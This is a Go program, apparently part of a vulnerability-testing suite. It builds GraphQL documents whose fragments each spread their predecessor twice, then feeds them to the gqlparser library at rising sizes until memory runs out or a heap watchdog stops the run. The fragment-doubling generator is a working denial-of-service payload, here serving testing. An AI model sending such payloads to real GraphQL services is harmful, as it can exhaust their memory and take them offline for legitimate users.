// Command gqlparser-02-nested-fragments — Fragment doubling — `FN` spreads `F(N-1)` twice — so a linear document expands to `2^n` selections when a consumer resolves fragments.
//
// Runs the shared go-ttt escalation harness: generate g(n), consume it, and print one line per level
// until the consumer dies or the watchdog fires. Every string the harness prints is fixed by the
// protocol run-all-povs-go.sh greps and build-analysis-summary.py regresses over.
//
//	go run .                  # escalate (what run-all-povs-go.sh does)
//	go run . -emit ../input   # regenerate the committed payloads
package main

import (
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"github.com/vektah/gqlparser/v2/ast"
	"github.com/vektah/gqlparser/v2/parser"

	"github.com/ssc-fort/go-ttt/escalate"
)

var (
	capGB      = flag.Float64("cap", 4, "abort the run if live heap exceeds this many GB (0 = no watchdog)")
	escalateOn = flag.Bool("escalate", false, "accepted for runner parity; escalation is the default mode")
	emitDir    = flag.String("emit", "", "write g(1..10) to this directory instead of escalating")
)

func main() {
	flag.Parse()
	_ = *escalateOn
	if *emitDir != "" {
		if err := emit(*emitDir); err != nil {
			fmt.Fprintln(os.Stderr, "emit:", err)
			os.Exit(1)
		}
		return
	}
	// Go has no hard heap cap (GOMEMLIMIT is a GC target), so the PoV's own watchdog is the only
	// bound. run-all-povs-go.sh reports a watchdog abort as out-of-memory.
	if *capGB > 0 {
		go heapWatchdog(*capGB, escalate.Abort)
	}
	escalate.Run(escalate.Spec{Generate: generate, Consume: consume})
}

// generate builds g(level): fragment doubling: each fragment spreads its predecessor twice
func generate(level int) ([]byte, error) {
	n := max(1, level)
	var b strings.Builder
	fmt.Fprintf(&b, "query{...F%d} fragment F0 on Query{b}", n)
	for k := 1; k <= n; k++ {
		fmt.Fprintf(&b, " fragment F%d on Query{...F%d ...F%d}", k, k-1, k-1)
	}
	return []byte(b.String()), nil
}

// consume runs the trigger: parser.ParseQuery parses the query document
func consume(data []byte) error {
	_, err := parser.ParseQuery(&ast.Source{Input: string(data)})
	if err != nil {
		return err
	}
	return nil
}

// emit writes g(1..10) into dir, which is how input/ was produced.
func emit(dir string) error {
	for n := 1; n <= 10; n++ {
		b, err := generate(n)
		if err != nil {
			return err
		}
		if err := os.WriteFile(filepath.Join(dir, fmt.Sprintf("nested-fragments-%d.graphql", n)), b, 0o644); err != nil {
			return err
		}
	}
	return nil
}

// heapWatchdog reports through report once live heap crosses limitGB. What the parser accumulates
// stays reachable, so the GC reclaims none of it and crossing the cap is terminal.
func heapWatchdog(limitGB float64, report func(string)) {
	limit := uint64(limitGB * (1 << 30))
	for {
		var m runtime.MemStats
		runtime.ReadMemStats(&m)
		if m.HeapAlloc > limit {
			report(fmt.Sprintf("watchdog: live heap passed %.1f GB and is still growing -> would OOM", limitGB))
			return
		}
		time.Sleep(20 * time.Millisecond)
	}
}
